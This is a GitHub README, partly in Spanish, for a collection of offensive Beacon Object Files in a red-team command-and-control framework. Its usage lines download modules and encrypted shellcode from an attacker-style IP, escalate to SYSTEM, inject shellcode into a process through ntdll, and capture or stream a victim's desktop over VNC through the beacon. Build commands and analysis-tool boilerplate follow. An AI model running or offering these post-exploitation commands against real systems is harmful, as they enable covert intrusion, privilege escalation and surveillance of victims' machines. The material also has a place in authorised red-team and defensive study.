# probofs
bofs pro

## BOF PRO
- Ejemplo de uso: bof:http://10.10.14.91/loader.x64.o 10.10.14.91:80/cipher.bin/key.bin
- Ejemplo de uso: bof:http://10.10.14.91/getsystem.x64.o
- Ejemplo de uso: bof:http://10.10.14.91/shellcodeloader.x64.o 6220/ntdll.dll/NtClose/10.10.14.91:80/shellcode.bin
- Ejemplo de uso: bof:http://10.10.14.91/sudo.x64.o
- Ejemplo de uso: bof:http://10.10.14.91/loader_fluc.x64.o 10.10.14.91:80/cipher.bin/key.bin
- Ejemplo de uso: bof:http://10.10.14.91/desktop_vnc.x64.o snap,50
- Ejemplo de uso: bof:http://10.10.14.91/desktop_vnc.x64.o serve,5900,view
- Ejemplo de uso: bof:http://10.10.14.91/desktop_vnc.x64.o stop

desktop_vnc captura el escritorio (GDI -> gris 8-bit -> RLE + base64 por el
canal del beacon) o lanza un servidor VNC RFB 3.8 view-only dentro del
propio beacon (serve view|full, stop lo baja con un named event).
Lab-tested contra WinBox (Windows 11, Administrator session): snap,50
entrega LZDESKTOP1 size=640x400 scale=50 fmt=gray-rle y el CSV del beacon
lo guarda como sessions/screenshots/<client>_<ts>_640x400.bmp.

## BUILDS

- se compila asi: ./buid.sh loader.c loader.x64.o
- se compila asi: ./buid.sh getsystem.c getsystem.x64.o
- se compila asi: ./buid.sh shellcodeloader.c shellcodeloader.x64.o
- se compila asi: ./buid.sh sudo.c sudo.x64.o
- se compila asi: ./buid.sh loader_fluc.c loader_fluc.x64.o
- se compila asi: ./buid.sh desktop_vnc.c desktop_vnc.x64.o


---
### Grisuno Offensive Security Ecosystem
This tool is part of a broader, synergistic RedTeam workflow:
- [LazyOwn](https://github.com/grisuno/LazyOwn): RedTeam/APT framework with AI-powered C&C, rootkits and malleable implants (Windows/Linux/Mac).
- [LazyOwnBT](https://github.com/grisuno/LazyOwnBT): Advanced complementary toolkit for BlueTeam professionals.
- [Lazymapd](https://github.com/grisuno/Lazymapd): Fast, customizable port scanner for firewall evasion.

<!-- readmenator-kb-link -->
## Knowledge Base

This project has been analyzed by [ReadMenator](https://github.com/grisuno/ReadMenator),
a zero-token polyglot static analysis tool. Regenerate with
`pip install readmenator && readmenator . --rebuild`. Analysis outputs:

- **[KNOWLEDGE_BASE.md](./KNOWLEDGE_BASE.md)** -- Full architecture reference with all
  classes, functions, imports, dependency graphs, UML class diagrams, security
  audit findings, community analysis, taint paths, hotspots, cycles, and more.
- **[readmenator-agent/](./readmenator-agent/)** -- Agent-friendly, grep-optimized index.
  - `INDEX.md` -- Quick reference: what each file does
  - `SYMBOLS.md` -- Every symbol with file:line
  - `ARCHITECTURE.md` -- Internal dependency pairs + external imports
  - `API.md` -- Public function contracts
  - `GOTCHAS.md` -- Change warnings (blast radius, cycles, hotspots)
  - `SECURITY.md` -- Findings by severity with fix hints
  - `MEMORY.md` -- Rules, workflow, style, deliverables, session log
  - `MANIFEST.json` -- Freshness (git_commit + source_fingerprint) + read order
  - `KB_<subsystem>.md` -- Per-subsystem context
  - `recipes/*.md` -- Grounded task guides (add-function, fix-cycle, ...)
- **[readmenator-wiki/](./readmenator-wiki/)** -- Navigable wiki (start here for the big picture).
  - `index.md` -- Entry point: overview, reading order, god nodes, connections
  - `community_*.md` -- One synthesis page per code community
  - `connections.json` -- Typed bridges between communities
  - `queries.md` -- Suggested questions + answer log
  - `REPORT.md` -- Honest audit: coverage, confidence, limits
- **[readmenator-graphrag/](./readmenator-graphrag/)** -- Zero-token GraphRAG index.
  - `index.json` + `REPORTS.md` -- Query with `readmenator . ask "<question>"`
- **[readmenator-apidocs/](./readmenator-apidocs/)** -- API reference (Sphinx/Doxygen style).
  - `index.md` + `modules/*.md` -- Signatures, parameters, returns, raises, examples, call graphs
  - `architecture.md` -- Tiered architecture + execution flows (control flow, call tree, sequence)
  - `classes.md`, `genindex.md`, `COVERAGE.md` -- Hierarchy, A-Z index, doc coverage + warnings
  - `index.html` + `api/` -- Offline searchable browser and machine-readable model (`api/index.json`, `api/modules/*.jsonl` one entity per line)
- **[readmenator-maps/](./readmenator-maps/)** -- Interactive gallery (`index.html`).
  - 5 system maps: architecture, workflow, sequence, dataflow, lifecycle
  - `graph-force.html` -- Force-graph explorer (2D/3D, reach, paths, lenses)
  - `graph-bundle.html` -- Edge bundle explorer (circle + sphere)
  - `components.html` -- Component diagrams
- **[docs/](./docs/)** -- Static site (GitHub Pages ready).
  - Gallery copy + `llms.txt` (agent entry point) + `md/` docs + video
- **[readmenator-diagrams/](./readmenator-diagrams/)** -- Component diagrams.
  - `analysis.json` + `graph LR` markdown + per-component pages + `index.html`
- **[readmenator-rules/](./readmenator-rules/)** -- Suggested Semgrep rules (`*.yml`),
  `yara_rules.yar` (YARA-lite) + `exclusions.yaml` (false-positive blocklist)
- **[readmenator.mp4](./readmenator.mp4)** -- Cinematic synthwave overview video
- **[.cursorrules](./.cursorrules)** -- Generated AI assistant rules
- **[readmenator_audit.sarif](./readmenator_audit.sarif)** -- SARIF v2.1.0 audit (when security scan is on)

Cache (`.readmenator_cache/`), packaged agent skills (`.claude/skills/`), and the
GitHub wiki mirror are also produced on `run`/`--rebuild`.

AI agents: Read `readmenator-wiki/index.md` first for the big picture, then `readmenator-agent/INDEX.md` for grep-friendly lookup.
Developers: Read `KNOWLEDGE_BASE.md` for full architecture reference, open `readmenator-maps/index.html` for the visual gallery.
<!-- /readmenator-kb-link -->

<!-- deploynator-footer -->

---

Deployed with [deploynator](https://github.com/grisuno/deploynator)

<!-- /deploynator-footer -->
